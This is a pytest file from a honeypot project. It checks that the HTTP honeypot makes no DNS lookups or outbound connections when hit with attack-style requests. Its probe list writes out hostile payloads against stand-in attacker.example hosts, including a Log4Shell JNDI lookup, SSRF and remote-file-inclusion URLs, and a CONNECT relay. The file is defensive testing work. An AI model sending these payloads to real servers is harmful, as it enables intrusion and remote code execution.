"""Requests that try to make the server reach out must never cause outbound activity."""

import socket
from pathlib import Path
from typing import Any

import pytest

from honeypot.config.loader import parse_config
from honeypot.core.engine import Engine
from honeypot.plugins import NetworkHoneypot
from honeypot.plugins.registry import create_registry
from honeypot.telemetry.events import EventType
from tests.helpers import RecordingSink, exchange

PROBES = [
    b"GET /?url=http://metadata.attacker.example/latest HTTP/1.1\r\nHost: a\r\n\r\n",
    b"GET http://callback.attacker.example/ HTTP/1.1\r\nHost: callback.attacker.example\r\n\r\n",
    b"CONNECT relay.attacker.example:443 HTTP/1.1\r\nHost: relay.attacker.example:443\r\n\r\n",
    b"GET / HTTP/1.1\r\nHost: a\r\nX-Api-Version: ${jndi:ldap://ldap.attacker.example/a}\r\n\r\n",
    b"GET /?page=http://rfi.attacker.example/shell.txt HTTP/1.1\r\nHost: a\r\n\r\n",
    b"GET / HTTP/1.1\r\nHost: a\r\nX-Forwarded-Host: fwd.attacker.example\r\n\r\n",
]


async def test_attack_payloads_cause_no_name_resolution_or_connections(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    config = parse_config(
        {"honeypots": [{"plugin": "http", "listen": [{"host": "127.0.0.1", "port": 0}]}]},
        base_dir=tmp_path,
    )
    sink = RecordingSink()
    engine = Engine(config, create_registry(include_entry_points=False), sinks=[sink])
    await engine.start()
    plugin = engine.plugins[0].plugin
    assert isinstance(plugin, NetworkHoneypot)
    port = plugin.listeners[0].addresses[0][1]

    lookups: list[Any] = []
    connects: list[Any] = []
    original_connect = socket.socket.connect

    def record_lookup(*args: Any, **kwargs: Any) -> Any:
        lookups.append(args)
        raise OSError("name resolution is not allowed in this test")

    def record_connect(self: socket.socket, address: Any) -> Any:
        if address != ("127.0.0.1", port):
            connects.append(address)
        return original_connect(self, address)

    monkeypatch.setattr(socket, "getaddrinfo", record_lookup)
    monkeypatch.setattr(socket, "gethostbyname", record_lookup)
    monkeypatch.setattr(socket.socket, "connect", record_connect)
    try:
        for probe in PROBES:
            assert (await exchange(port, probe)).startswith(b"HTTP/1.1 ")
    finally:
        monkeypatch.undo()
        await engine.stop()

    assert lookups == []
    assert connects == []
    assert len(sink.of_type(EventType.REQUEST_RECEIVED)) == len(PROBES)
